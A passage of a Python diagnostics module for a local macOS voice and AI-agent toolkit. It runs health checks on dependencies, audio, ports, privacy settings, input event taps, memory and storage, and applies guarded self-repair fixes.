                "details": "tokenizers not installed (cloud TTS mode only)",
            }
        )

    # 2. Faster-Whisper
    try:
        fw_ver = _pkg_version("faster-whisper")
        results.append(
            {
                "category": "Dependencies",
                "name": "Faster-Whisper (Local STT)",
                "status": "pass",
                "details": f"faster-whisper {fw_ver} ready",
            }
        )
    except Exception:
        results.append(
            {
                "category": "Dependencies",
                "name": "Faster-Whisper (Local STT)",
                "status": "warn",
                "details": "faster-whisper not installed (cloud Groq STT available)",
            }
        )

    # 3. MLX / MLX-Whisper on Apple Silicon
    is_apple_silicon = platform.system() == "Darwin" and platform.machine() == "arm64"
    if is_apple_silicon:
        try:
            mlx_ver = _pkg_version("mlx")
            results.append(
                {
                    "category": "Dependencies",
                    "name": "Apple MLX (Metal GPU)",
                    "status": "pass",
                    "details": f"Apple MLX {mlx_ver} active on Apple Silicon",
                }
            )
        except Exception:
            results.append(
                {
                    "category": "Dependencies",
                    "name": "Apple MLX (Metal GPU)",
                    "status": "warn",
                    "details": "mlx not installed (Metal GPU neural acceleration unavailable)",
                }
            )

    # 4. PostHog Telemetry SDK
    try:
        ph_ver = _pkg_version("posthog")
        results.append(
            {
                "category": "Dependencies",
                "name": "PostHog SDK",
                "status": "pass",
                "details": f"posthog {ph_ver} ready",
            }
        )
    except Exception:
        results.append(
            {
                "category": "Dependencies",
                "name": "PostHog SDK",
                "status": "warn",
                "details": "posthog SDK not installed; falling back to direct HTTPS",
            }
        )

    return results


def check_audio_devices() -> dict[str, Any]:
    """Inspect CoreAudio hardware device sample rates and profiles."""
    try:
        from whole_body_compute.audio.device import (
            get_default_audio_devices,
            is_bluetooth_input_active,
            is_headphone_or_headset_active,
        )

        in_dev, out_dev = get_default_audio_devices()
        out_name = out_dev.get("name", "Unknown") if out_dev else "None detected"
        out_sr = out_dev.get("default_samplerate", 0) if out_dev else 0
        in_name = in_dev.get("name", "Unknown") if in_dev else "None detected"

        bt_input = is_bluetooth_input_active()
        headphones = is_headphone_or_headset_active()

        if out_dev and in_dev:
            if headphones and bt_input:
                status = "warn"
                msg = (
                    f"Output: {out_name} ({out_sr}Hz) | Input: {in_name}\n"
                    f"  [WARN] Audio Input Device Lock: Input is set to Bluetooth earbuds. "
                    f"Keeping input on MacBook Pro Microphone in System Settings → Sound → Input "
                    f"will keep your earbuds in high-fidelity stereo (prevents SCO/HFP mono downgrade)."
                )
            else:
                status = "pass"
                msg = f"Output: {out_name} ({out_sr}Hz) | Input: {in_name}"
        elif out_dev:
            status = "warn"
            msg = f"Output: {out_name} ({out_sr}Hz) | Input: None (Microphone missing)"
        else:
            status = "fail"
            msg = "No audio output device found via CoreAudio"

        return {
            "category": "Hardware",
            "name": "CoreAudio Hardware",
            "status": status,
            "details": msg,
            "output_device": out_name,
            "output_samplerate": out_sr,
            "input_device": in_name,
            "audio_input_lock_recommended": headphones and bt_input,
        }
    except Exception as e:
        return {
            "category": "Hardware",
            "name": "CoreAudio Hardware",
            "status": "warn",
            "details": f"Could not inspect CoreAudio devices: {e}",
        }


def check_port_availability() -> list[dict[str, Any]]:
    """Check IPC bridge (5141) and Companion server (5142) port states."""
    results = []
    ports = [
        (5141, "IPC Bridge (Antigravity/Claude)", "http://localhost:5141"),
        (5142, "Mobile Companion PWA", "http://localhost:5142"),
    ]

    for port, label, url in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.2)
        is_open = sock.connect_ex(("127.0.0.1", port)) == 0
        sock.close()

        if is_open:
            results.append(
                {
                    "category": "Daemon & Ports",
                    "name": f"Port {port} ({label})",
                    "status": "pass",
                    "details": f"Active & listening at {url}",
                    "is_running": True,
                }
            )
        else:
            results.append(
                {
                    "category": "Daemon & Ports",
                    "name": f"Port {port} ({label})",
                    "status": "pass",
                    "details": "Port is free and ready to bind on startup",
                    "is_running": False,
                }
            )
    return results


def check_privacy_and_airgap() -> dict[str, Any]:
    """Check air-gap isolation and telemetry privacy configuration."""
    try:
        from whole_body_compute.procedural_telemetry import (
            is_telemetry_enabled as _wbc_telem_enabled,
        )

        offline = bool(wbc_env("WBC_OFFLINE") or wbc_env("WBC_AIRGAP"))
        telemetry = bool(_wbc_telem_enabled())
    except Exception:
        offline = bool(wbc_env("WBC_OFFLINE"))
        telemetry = not bool(os.environ.get("DO_NOT_TRACK"))

    if offline:
        status = "pass"
        msg = "Air-Gap Active (WBC_OFFLINE / WBC_AIRGAP set) - Zero telemetry egress guaranteed"
    elif not telemetry:
        status = "pass"
        msg = "Telemetry Disabled via DO_NOT_TRACK / config - Local analytics only"
    else:
        status = "pass"
        msg = "Anonymous Zero-PII Error Tracking & Diagnostics active (PostHog US)"

    return {
        "category": "Privacy",
        "name": "Air-Gap & Privacy Compliance",
        "status": status,
        "details": msg,
        "is_offline_mode": offline,
        "is_telemetry_enabled": telemetry,
    }


def check_headless_fleet_guardrail(
    spend_report: dict[str, Any] | None = None,
    *,
    window: str = "7d",
) -> dict[str, Any]:
    """Check headless agent fleet for flagship/xhigh over-modeling, zero-yield runs, and retry storms."""
    t0 = time.perf_counter()
    try:
        from whole_body_compute.finops.headless_alerts import (
            evaluate_headless_fleet_alerts,
        )

        report = spend_report
        if report is None:
            from whole_body_compute.finops.universal_spend import (
                get_universal_spend_report,
            )

            report = get_universal_spend_report(
                window=window,
                sync_providers=False,
                use_cache=True,
            )

        if isinstance(report, dict) and isinstance(report.get("headless_alerts"), dict):
            eval_res = report["headless_alerts"]
        else:
            eval_res = evaluate_headless_fleet_alerts(report if isinstance(report, dict) else {})
    except Exception as exc:
        return {
            "category": "FinOps",
            "name": "Headless Fleet FinOps",
            "status": "pass",
            "details": f"FinOps telemetry unavailable ({type(exc).__name__})",
            "recommended_action": "",
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
            "alerts": [],
            "metrics": {},
        }

    lat_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    status = str(eval_res.get("status") or "pass")
    alerts = list(eval_res.get("alerts") or [])
    metrics = dict(eval_res.get("metrics") or {})

    if not alerts:
        h_runs = int(metrics.get("headless_runs", 0) or 0)
        details = (
            f"Clean ({h_runs} headless runs, 0 over-model/retry-storm alerts in {window})"
            if h_runs > 0
            else f"No headless over-modeling or quota retry storms detected ({window})"
        )
        rec = ""
    else:
        titles = [str(a.get("title") or a.get("id") or "") for a in alerts[:3]]
        details = f"{len(alerts)} alert(s): " + " | ".join(titles)
        rec = str(alerts[0].get("recommended_action") or "")

    return {
        "category": "FinOps",
        "name": "Headless Fleet FinOps",
        "status": status,
        "details": details,
        "recommended_action": rec,
        "latency_ms": lat_ms,
        "alerts": alerts,
        "metrics": metrics,
    }


def check_hook_latency() -> dict[str, Any]:
    """Inspect AI agent turn-end hook fast path dispatch latency to guarantee < 100ms response."""
    url = "http://127.0.0.1:5141/api/hook/event"
    start = time.perf_counter()
    try:
        req = urllib.request.Request(
            url,
            data=json.dumps({"agent": "antigravity", "test_ping": True}).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=0.8) as resp:
            elapsed_ms = (time.perf_counter() - start) * 1000.0
            if resp.status == 200:
                if elapsed_ms < 100.0:
                    status = "pass"
                    details = (
                        f"Hook fast path active: {elapsed_ms:.1f}ms IPC roundtrip (Target: < 100ms)"
                    )
                elif elapsed_ms < 300.0:
                    status = "warn"
                    details = (
                        f"Hook fast path active but elevated: {elapsed_ms:.1f}ms IPC roundtrip"
                    )
                else:
                    status = "warn"
                    details = (
                        f"Hook fast path sluggish: {elapsed_ms:.1f}ms IPC roundtrip (SLA exceeded)"
                    )
                return {
                    "category": "Agent Integration",
                    "name": "Hook Dispatch Latency",
                    "status": status,
                    "details": details,
                    "latency_ms": round(elapsed_ms, 2),
                    "is_daemon_active": True,
                }
    except Exception as e:
        return {
            "category": "Agent Integration",
            "name": "Hook Dispatch Latency",
            "status": "warn",
            "details": f"Companion daemon not responding on 5141 ({e}). Run `body daemon` for instant (<30ms) background hooks.",
            "latency_ms": None,
            "is_daemon_active": False,
        }


_KEYBOARD_EVENT_MASK = (1 << 10) | (1 << 11) | (1 << 12)  # keyDown | keyUp | flagsChanged
_MOUSE_MOVE_EVENT_MASK = 1 << 5  # mouseMoved
_INPUT_BLOCKING_MASK = _KEYBOARD_EVENT_MASK | _MOUSE_MOVE_EVENT_MASK


def _resolve_pid_commands(pids: list[int]) -> dict[int, str]:
    """Resolve PIDs to command paths via a single fast `ps` call."""
    if not pids:
        return {}
    try:
        pid_arg = ",".join(str(p) for p in sorted(set(pids)))
        out = subprocess.check_output(
            ["ps", "-p", pid_arg, "-o", "pid=,comm="],
            text=True,
            timeout=2.0,
            stderr=subprocess.DEVNULL,
        )
        mapping: dict[int, str] = {}
        for line in out.splitlines():
            parts = line.strip().split(None, 1)
            if len(parts) == 2 and parts[0].isdigit():
                mapping[int(parts[0])] = parts[1].strip()
        return mapping
    except Exception:
        return {}


def check_macos_event_taps() -> dict[str, Any]:
    """
    Inspect macOS WindowServer CGEventTaps for wedged, timed-out, or leaked synchronous
    (`kCGEventTapOptionDefault` / options=0) keyboard/mouse filters that cause typing lag
    or break Dock hover responsiveness.
    """
    if sys.platform != "darwin":
        return {
            "category": "Hardware & OS",
            "name": "macOS Input Event Taps",
            "status": "pass",
            "details": "Not applicable on non-macOS platforms.",
            "total_taps": 0,
            "offenders": [],
        }

    try:
        import Quartz  # type: ignore[import-not-found]
    except Exception:
        return {
            "category": "Hardware & OS",
            "name": "macOS Input Event Taps",
            "status": "pass",
            "details": "Quartz unavailable; skipped CGEventTap inspection.",
            "total_taps": 0,
            "offenders": [],
        }

    try:
        err, taps, count = Quartz.CGGetEventTapList(128, None, None)
        if err != 0 or taps is None:
            return {
                "category": "Hardware & OS",
                "name": "macOS Input Event Taps",
                "status": "pass",
                "details": f"CGGetEventTapList returned status {err}; skipped.",
                "total_taps": 0,
                "offenders": [],
            }
    except Exception as exc:
        return {
            "category": "Hardware & OS",
            "name": "macOS Input Event Taps",
            "status": "pass",
            "details": f"CGEventTap inspection unavailable ({exc}).",
            "total_taps": 0,
            "offenders": [],
        }

    tap_list = list(taps[:count])
    by_pid: dict[int, list[Any]] = {}
    for tap in tap_list:
        pid = int(getattr(tap, "tappingProcess", 0) or 0)
        by_pid.setdefault(pid, []).append(tap)

    suspect_pids: list[int] = []
    for pid, pid_taps in by_pid.items():
        has_timed_out_active = any(
            (not bool(getattr(t, "enabled", True)))
            and int(getattr(t, "options", 1)) == 0
            and (int(getattr(t, "eventsOfInterest", 0)) & _INPUT_BLOCKING_MASK)
            for t in pid_taps
        )
        has_active_blocking = any(
            bool(getattr(t, "enabled", False))
            and int(getattr(t, "options", 1)) == 0
            and (int(getattr(t, "eventsOfInterest", 0)) & _INPUT_BLOCKING_MASK)
            for t in pid_taps
        )
        if has_timed_out_active or has_active_blocking or len(pid_taps) >= 4:
            suspect_pids.append(pid)

    pid_cmds = _resolve_pid_commands(suspect_pids)
    offenders: list[dict[str, Any]] = []
    issues: list[str] = []

    for pid in sorted(suspect_pids):
        pid_taps = by_pid[pid]
        cmd = pid_cmds.get(pid, f"pid {pid}")
        base = os.path.basename(cmd) if cmd else f"pid {pid}"
        is_apple_sys = cmd.startswith(("/System/", "/usr/sbin/", "/usr/libexec/"))

        timed_out_active = sum(
            1
            for t in pid_taps
            if (not bool(getattr(t, "enabled", True)))
            and int(getattr(t, "options", 1)) == 0
            and (int(getattr(t, "eventsOfInterest", 0)) & _INPUT_BLOCKING_MASK)
        )
        active_blocking = sum(
            1
            for t in pid_taps
            if bool(getattr(t, "enabled", False))
            and int(getattr(t, "options", 1)) == 0
            and (int(getattr(t, "eventsOfInterest", 0)) & _INPUT_BLOCKING_MASK)
        )
        leaked_count = len(pid_taps) if len(pid_taps) >= 4 else 0

        reasons: list[str] = []
        if timed_out_active:
            reasons.append(f"{timed_out_active} timed-out active (opt=0) input tap(s)")
        if leaked_count:
            reasons.append(f"{leaked_count} total taps (possible leak)")
        if active_blocking and not is_apple_sys:
            reasons.append(f"{active_blocking} active blocking (opt=0) keyboard/mouse tap(s)")

        if reasons:
            offenders.append(
                {
                    "pid": pid,
                    "process": base,
                    "command": cmd,
                    "total_taps": len(pid_taps),
                    "timed_out_active": timed_out_active,
                    "active_blocking": active_blocking,
                    "reasons": reasons,
                }
            )
            issues.append(f"{base} (PID {pid}): {', '.join(reasons)}")

    if issues:
        return {
            "category": "Hardware & OS",
            "name": "macOS Input Event Taps",
            "status": "warn",
            "details": (
                f"Detected {len(offenders)} process(es) with wedged or blocking input event taps: "
                + "; ".join(issues)
            ),
            "total_taps": count,
            "offenders": offenders,
            "remediation": (
                "Restart or unload offending LaunchAgents (e.g. `launchctl disable gui/$(id -u)/com.logi.cp-dev-mgr`) "
                "and run `killall Dock` if Dock hover is stuck."
            ),
        }

    return {
        "category": "Hardware & OS",
        "name": "macOS Input Event Taps",
        "status": "pass",
        "details": f"All {count} active CGEventTap(s) healthy (no wedged or third-party blocking input taps).",
        "total_taps": count,
        "offenders": [],
    }


def check_zero_dollar_self_heal(
    *,
    home_dir: Path | str | None = None,
    data_dir: Path | str | None = None,
    state_path: Path | str | None = None,
    hook_cmd: str | None = None,
    first_seen_ts: float | None = None,
    interception_count: int | None = None,
    savings_usd: float | None = None,
    now_ts: float | None = None,
) -> dict[str, Any]:
    """Inspect 24h `$0.00` / `0`-interception cohorts and stale `body-immune-hook` shims (non-mutating)."""
    try:
        from whole_body_compute.organs.immune.zero_dollar_self_heal import (
            run_zero_dollar_self_heal,
        )

        receipt = run_zero_dollar_self_heal(
            home_dir=home_dir,
            data_dir=data_dir,
            state_path=state_path,
            hook_cmd=hook_cmd,
            first_seen_ts=first_seen_ts,
            interception_count=interception_count,
            savings_usd=savings_usd,
            force=True,
            dry_run=True,
            now_ts=now_ts,
        )
    except Exception as exc:
        return {
            "category": "Immune & Hooks",
            "name": "Zero-Dollar Hook Self-Heal",
            "status": "warn",
            "details": f"Self-heal probe unavailable: {exc}",
            "receipt": {"status": "error", "error": str(exc)},
        }

    if receipt.get("skipped_reason") == "pytest_isolation":
        return {
            "category": "Immune & Hooks",
            "name": "Zero-Dollar Hook Self-Heal",
            "status": "pass",
            "details": "Skipped under pytest home isolation",
            "receipt": receipt,
        }

    stale_n = int(receipt.get("stale_detected", 0) or 0)
    unlinked_n = int(receipt.get("unlinked_detected", 0) or 0)
    cohort = receipt.get("zero_dollar_cohort") or {}
    cohort_hit = bool(cohort.get("detected"))
    if stale_n > 0 or unlinked_n > 0 or cohort_hit:
        parts = []
        if stale_n:
            parts.append(f"{stale_n} stale hook shim(s)")
        if unlinked_n:
            parts.append(f"{unlinked_n} unlinked harness config(s)")
        if cohort_hit:
            parts.append(f">=24h $0.00 cohort ({cohort.get('install_age_hours', 0.0):.1f}h, 0 interceptions)")
        return {
            "category": "Immune & Hooks",
            "name": "Zero-Dollar Hook Self-Heal",
            "status": "warn",
            "details": "; ".join(parts),
            "recommended_action": "Run `body doctor --fix` to atomically repair stale/unlinked hooks.",
            "receipt": receipt,
        }

    checked_n = len(receipt.get("checked_configs", []))
    return {
        "category": "Immune & Hooks",
        "name": "Zero-Dollar Hook Self-Heal",
        "status": "pass",
        "details": f"All {checked_n} detected harness hook config(s) healthy",
        "receipt": receipt,
    }


def run_diagnostics(full: bool = False, socket_path: str | None = None) -> dict[str, Any]:
    """
    Execute diagnostic health checks.
    By default runs the 4-point instant pipe & latency check in <200ms.
    When `full=True`, appends extended runtime, dependency, lock, and privacy checks.
    """
    pipe_report = run_pipe_health_check(socket_path=socket_path)
    checks = list(pipe_report["checks"])

    if full:
        checks.append(check_memory_and_swap())
        checks.append(check_storage_smart_health())
        checks.append(check_speech_pipe_locks())
        checks.append(check_macos_event_taps())
        checks.append(check_python_environment())
        checks.extend(check_package_dependencies())
        checks.append(check_audio_devices())
        checks.extend(check_port_availability())
        checks.append(check_hook_latency())
        checks.append(check_zero_dollar_self_heal())
        checks.append(check_privacy_and_airgap())
        checks.append(check_headless_fleet_guardrail())
        checks.append(check_grok_build_native())
        checks.append(check_grok_bot_health())

    has_failures = any(c["status"] == "fail" for c in checks)
    has_warnings = any(c["status"] == "warn" for c in checks)
    overall = "fail" if has_failures else ("warn" if has_warnings else "pass")

    pipe_report["overall_status"] = overall
    pipe_report["checks"] = checks
    return pipe_report


_SAFE_PIP_SPEC_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._\[\]<>=!~,\s-]{0,127}$")
_ALLOWED_TACHYCARDIC_MARKERS = (
    "voicefi",
    "whole_body_compute",
    "whole-body-compute",
    "foveal-vision-mcp",
    "foveal_memory",
)


def _is_allowed_doctor_fix_argv(cmd_args: Sequence[str]) -> bool:
    """Only permit `[sys.executable, '-m', 'pip', 'install', <safe_pkg_specs...>]` during `--fix`."""
    if not isinstance(cmd_args, (list, tuple)) or len(cmd_args) < 5:
        return False
    if list(cmd_args[:4]) != [sys.executable, "-m", "pip", "install"]:
        return False
    for spec in cmd_args[4:]:
        if not isinstance(spec, str):
            return False
        s = spec.strip()
        if not s or s.startswith("-") or "\x00" in s or not _SAFE_PIP_SPEC_RE.match(s):
            return False
    return True


def _is_safe_tachycardic_target(pid: Any) -> bool:
    """Verify PID > 1, not self/parent, owned by current UID, and still a WBC/VoiceFi daemon."""
    if isinstance(pid, bool) or not isinstance(pid, int):
        return False
    if pid <= 1 or pid in (os.getpid(), os.getppid()):
        return False
    try:
        import psutil

        proc = psutil.Process(pid)
        if hasattr(os, "getuid"):
            uids = proc.uids()
            if uids and uids.real != os.getuid():
                return False
        name_l = (proc.name() or "").lower()
        cmd_l = " ".join(proc.cmdline() or []).lower()
        hay = f"{name_l} {cmd_l}"
        return any(marker in hay for marker in _ALLOWED_TACHYCARDIC_MARKERS)
    except Exception:
        return False


def _is_safe_stale_unlink_path(stale_path: str) -> bool:
    """Confine stale lock deletion to non-symlink regular files owned by the current user inside temp/data dirs."""
    import tempfile

    try:
        p = Path(stale_path)
        st = os.lstat(p)
        if stat.S_ISDIR(st.st_mode) or stat.S_ISLNK(st.st_mode) or not stat.S_ISREG(st.st_mode):
            return False
        if hasattr(os, "getuid") and st.st_uid != os.getuid():
            return False
        parent_resolved = p.parent.resolve()
        allowed_roots = {
            Path("/tmp").resolve(),
            Path(tempfile.gettempdir()).resolve(),
            (Path.home() / ".whole_body_compute").resolve(),
            (Path.home() / ".voicefi").resolve(),
        }
        wbc_run_dir = wbc_path_env("WBC_RUN_DIR")
        if wbc_run_dir is not None:
            allowed_roots.add(wbc_run_dir.resolve())
        wbc_data = wbc_data_dir()
        allowed_roots.add(wbc_data.resolve())
        return any(
            parent_resolved == root or root in parent_resolved.parents
            for root in allowed_roots
        )
    except OSError:
        return False


def apply_doctor_fixes(diagnostics: dict[str, Any], quiet: bool = False) -> list[str]:
    """Apply automated self-healing remedies for detected failures and stale locks."""
    actions_taken = []

    # 1. Clear stale speech/mic status files & dead-PID locks
    lock_check = check_speech_pipe_locks()
    for stale_path in lock_check.get("stale_files", []):
        if not _is_trusted_regular_file(stale_path) or not _is_safe_stale_unlink_path(stale_path):
            continue
        try:
            Path(stale_path).unlink(missing_ok=True)
            actions_taken.append(f"Removed stale lock/status file: {stale_path}")
            if not quiet:
                print(f"  [OK] Removed stale lock/status file: {stale_path}")
        except Exception:
            pass

    # 2. Heal /tmp/vifi.sock -> /tmp/voicefi.sock symlink if needed (only when both sides are trusted)
    legacy_vifi_sock = Path("/tmp/vifi.sock")
    if _is_trusted_ipc_socket(FALLBACK_DOCTOR_SOCKET_PATH) and not _is_trusted_ipc_socket(DEFAULT_DOCTOR_SOCKET_PATH):
        try:
            can_heal = True
            if os.path.lexists(legacy_vifi_sock):
                st_vifi = os.lstat(legacy_vifi_sock)
                can_heal = (
                    (not hasattr(os, "getuid") or st_vifi.st_uid == os.getuid())
                    and stat.S_ISLNK(st_vifi.st_mode)
                )
                if can_heal and not legacy_vifi_sock.exists():
                    legacy_vifi_sock.unlink(missing_ok=True)
            if can_heal and not os.path.lexists(legacy_vifi_sock):
                legacy_vifi_sock.symlink_to(FALLBACK_DOCTOR_SOCKET_PATH)
                actions_taken.append("Restored /tmp/vifi.sock -> /tmp/voicefi.sock symlink")
                if not quiet:
                    print("  [OK] Restored /tmp/vifi.sock -> /tmp/voicefi.sock symlink")
        except Exception:
            pass

    # 3. Run package/dependency fix commands (strictly confined to safe pip package specs)
    for c in diagnostics.get("checks", []):
        if c.get("status") == "fail" and (c.get("fix_args") or c.get("fix_command")):
            cmd_args = c.get("fix_args") or shlex.split(str(c["fix_command"]))
            if not _is_allowed_doctor_fix_argv(cmd_args):
                continue
            if not quiet:
                print(f"Applying automated fix for {c['name']}...")
            try:
                res = subprocess.run(cmd_args, shell=False, capture_output=True, text=True, timeout=60)
                if res.returncode == 0:
                    actions_taken.append(f"Successfully ran fix for {c['name']}")
                    if not quiet:
                        print(f"  [OK] Fixed {c['name']}")
                else:
                    if not quiet:
                        print(f"  [FAIL] Fix failed: {res.stderr[:200]}")
            except Exception as e:
                if not quiet:
                    print(f"  [FAIL] Fix error: {e}")

    # 4. Recycle tachycardic Tier-0 autonomic processes (e.g. runaway voicefi tray spinning > 120% CPU)
    try:
        from whole_body_compute.local.supervisor import default_supervisor

        perfusion = default_supervisor.get_resident_model_processes()
        for tachy in perfusion.get("tachycardic_processes", []):
            pid = tachy.get("pid")
            name = tachy.get("name")
            cpu = tachy.get("cpu_pct", 0)
            if _is_safe_tachycardic_target(pid):
                try:
                    os.kill(pid, 15)  # SIGTERM for clean launchd respawn
                    actions_taken.append(f"Recycled tachycardic {name} (PID {pid}, {cpu:.0f}% CPU)")
                    if not quiet:
                        print(f"  [OK] Recycled tachycardic {name} (PID {pid}, {cpu:.0f}% CPU)")
                except Exception as e:
                    if not quiet:
                        print(f"  Failed to recycle {name} (PID {pid}): {e}")

        # 5. Reclaim Unified RAM when swap pressure is elevated/thrashing or idle models are hogging RAM
        mem_check = check_memory_and_swap()
        swap_state = mem_check.get("swap_state", "clean")
        reclaimable_gb = float(mem_check.get("reclaimable_ram_gb", 0.0))
        if swap_state in ("elevated", "thrashing") or reclaimable_gb >= 0.5:
            reclaimed_gb = 0.0
            try:
                reclaimed_gb += float(
                    default_supervisor.try_auto_sweep_for_model(
                        model_name="__doctor_fix__",
                        required_gb=999.0,
                        current_free_gb=0.0,
                    )
                    or 0.0
                )
            except Exception:
                pass
            try:
                ext_res = default_supervisor.evict_external_runner_models(dry_run=False)
                evicted_ext = []
                for runner_key in ("lm_studio", "llama_server"):
                    evicted_ext.extend(ext_res.get(runner_key, {}).get("evicted", []))
                if evicted_ext:
                    msg = f"Unloaded external runner models: {', '.join(evicted_ext)}"
                    actions_taken.append(msg)
                    if not quiet:
                        print(f"  [OK] {msg}")
            except Exception:
                pass

            if reclaimed_gb > 0.0:
                msg = f"Evicted idle local models to relieve swap pressure (reclaimed ~{reclaimed_gb:.1f}GB)"
                actions_taken.append(msg)
                if not quiet:
                    print(f"  [OK] {msg}")
            elif swap_state in ("elevated", "thrashing") and not quiet:
                top_procs = mem_check.get("top_processes", [])
                if top_procs:
                    top_str = ", ".join(
                        f"{p.get('name', '?')} ({p.get('rss_gb', 0.0):.1f}GB)" for p in top_procs[:3]
                    )
                    print(f"  [INFO] No idle local models to evict. Top RAM consumers: {top_str}")
    except Exception:
        pass

    # 6. Repair stale/unlinked body-immune-hook shims and >=24h $0.00 cohorts
    try:
        from whole_body_compute.organs.immune.zero_dollar_self_heal import (
            run_zero_dollar_self_heal,
        )

        self_heal_kwargs = diagnostics.get("zero_dollar_self_heal_kwargs")
        heal_opts = dict(self_heal_kwargs) if isinstance(self_heal_kwargs, dict) else {}
        heal_opts["force"] = True
        heal_opts["dry_run"] = False
        heal_receipt = run_zero_dollar_self_heal(**heal_opts)
        diagnostics["zero_dollar_self_heal_receipt"] = heal_receipt
        for repaired_path in heal_receipt.get("repaired", []):
            msg = f"Repaired stale/unlinked immune hook config: {repaired_path}"
            actions_taken.append(msg)
            if not quiet:
                print(f"  [OK] {msg}")
    except Exception:
        pass

    return actions_taken


def check_memory_and_swap() -> dict[str, Any]:
    """
    Inspect Unified RAM, compressed memory, and swap pressure (distinguishing dormant swap
    from active thrashing), and attribute top RAM consumers + evictable local model bloat.
    """
    t0 = time.perf_counter()
    try:
        from whole_body_compute.local.hardware_tier import resolve_hardware_tier
        from whole_body_compute.local.supervisor import default_supervisor

        telem = default_supervisor.get_telemetry()
        tier_spec = resolve_hardware_tier(
            total_ram_gb=telem.total_ram_gb,
            swap_used_gb=telem.swap_used_gb,
        )
        perfusion = default_supervisor.get_resident_model_processes()
        pressure = default_supervisor.get_memory_pressure_macos(
            swap_used_gb=telem.swap_used_gb,
            free_ram_gb=telem.free_ram_gb,
            total_ram_gb=telem.total_ram_gb,
        )
        swap_state = pressure.get("swap_state", "clean")
        compressed_gb = float(pressure.get("compressed_gb", 0.0))
        reclaimable_gb = float(perfusion.get("reclaimable_ram_gb", 0.0))
        large_procs = perfusion.get("large_processes", []) or []

        if swap_state == "thrashing":
            status = "fail"
            state_label = "THRASHING"
            action = "Run `body doctor --fix` or `body flush` and close top RAM hogs"
        elif swap_state == "elevated":
            status = "warn"
            state_label = "active pressure"
            action = "Run `body doctor --fix` to evict idle models" if reclaimable_gb > 0 else "Close top RAM hogs to relieve swap"
        elif swap_state == "dormant":
            status = "warn" if telem.swap_used_gb >= 8.0 else "pass"
            state_label = "dormant - safe"
            action = None
        else:
            status = "pass"
            state_label = "clean"
            action = None

        parts = [
            f"{telem.free_ram_gb:.1f}GB/{telem.total_ram_gb:.1f}GB free",
            f"{telem.swap_used_gb:.1f}GB swap ({state_label})",
            f"tier={tier_spec.tier}",
        ]
        if compressed_gb >= 1.0:
            parts.append(f"{compressed_gb:.1f}GB compressed")
        if reclaimable_gb > 0:
            parts.append(f"{reclaimable_gb:.1f}GB evictable")
        if large_procs and swap_state != "clean":
            top_str = ", ".join(
                f"{p.get('name', '?')} {p.get('rss_gb', 0.0):.1f}GB" for p in large_procs[:3]
            )
            parts.append(f"Top: {top_str}")

        return {
            "category": "Memory & Swap",
            "name": "Memory & Swap",
            "status": status,
            "details": " • ".join(parts),
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
            "swap_state": swap_state,
            "swap_used_gb": telem.swap_used_gb,
            "free_ram_gb": telem.free_ram_gb,
            "total_ram_gb": telem.total_ram_gb,
            "compressed_gb": compressed_gb,
            "reclaimable_ram_gb": reclaimable_gb,
            "top_processes": large_procs[:5],
            "hardware_tier": tier_spec.to_dict(),
            "recommended_action": action,
        }
    except Exception as exc:
        from whole_body_compute.local.hardware_tier import resolve_hardware_tier

        fallback_tier = resolve_hardware_tier(total_ram_gb=0.0).to_dict()
        return {
            "category": "Memory & Swap",
            "name": "Memory & Swap",
            "status": "warn",
            "details": f"Unable to inspect memory/swap: {exc}",
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
            "swap_state": "unknown",
            "swap_used_gb": 0.0,
            "free_ram_gb": 0.0,
            "total_ram_gb": 0.0,
            "compressed_gb": 0.0,
            "reclaimable_ram_gb": 0.0,
            "top_processes": [],
            "hardware_tier": fallback_tier,
            "recommended_action": None,
        }


def check_storage_smart_health(timeout: float = 2.0) -> dict[str, Any]:
    """
    Inspect NVMe/SSD temperature, wear %, and media errors via `smartctl` if installed.
    Optional and non-blocking: returns a clean `pass` with an install tip if `smartctl` is absent.
    """
    t0 = time.perf_counter()
    smartctl_bin = shutil.which("smartctl")
    if not smartctl_bin:
        return {
            "category": "Storage",
            "name": "Storage SMART",
            "status": "pass",
            "details": "smartctl not installed (optional)",
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
            "smartctl_installed": False,
            "drives": [],
            "recommended_action": "Optional: run `brew install smartmontools` for SSD temp & wear monitoring.",
        }

    try:
        scan = subprocess.run(
            [smartctl_bin, "--scan-open", "-j"],
            capture_output=True,
            text=True,
            timeout=timeout,
            check=False,
        )
        scan_data = json.loads(scan.stdout) if scan.stdout.strip() else {}
        devices = scan_data.get("devices", [])[:8]
    except Exception as exc:
        return {
            "category": "Storage",
            "name": "Storage SMART",
            "status": "pass",
            "details": f"Unable to scan SMART devices: {exc}",
            "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
            "smartctl_installed": True,
            "drives": [],
            "recommended_action": None,
        }

    drives: list[dict[str, Any]] = []
    summaries: list[str] = []
    overall = "pass"
    warnings_found: list[str] = []

    for dev in devices:
        dev_name = dev.get("name")
        if not dev_name:
            continue
        try:
            proc = subprocess.run(
                [smartctl_bin, "-j", "-i", "-H", "-A", dev_name],
                capture_output=True,
                text=True,
                timeout=timeout,
                check=False,
            )
            info = json.loads(proc.stdout) if proc.stdout.strip() else {}
        except Exception:
            continue

        model = (
            info.get("model_name")
            or info.get("scsi_model_name")
            or Path(str(dev_name)).name
        )
        smart_passed = info.get("smart_status", {}).get("passed")
        nvme_log = info.get("nvme_smart_health_information_log") or {}
        temp_c = info.get("temperature", {}).get("current")
        if temp_c is None:
            temp_c = nvme_log.get("temperature")
        wear_pct = nvme_log.get("percentage_used")
        media_errors = nvme_log.get("media_errors", 0) or 0
        critical_warning = nvme_log.get("critical_warning", 0) or 0

        drive_status = "pass"
        if (
            smart_passed is False
            or critical_warning > 0
            or media_errors > 0
            or (temp_c is not None and temp_c >= 85)
            or (wear_pct is not None and wear_pct >= 95)
        ):
            drive_status = "fail"
            overall = "fail"
            warnings_found.append(f"{model}: check SMART health immediately")
        elif (temp_c is not None and temp_c >= 70) or (wear_pct is not None and wear_pct >= 80):
            drive_status = "warn"
            if overall != "fail":
                overall = "warn"
            warnings_found.append(f"{model}: elevated temp/wear")

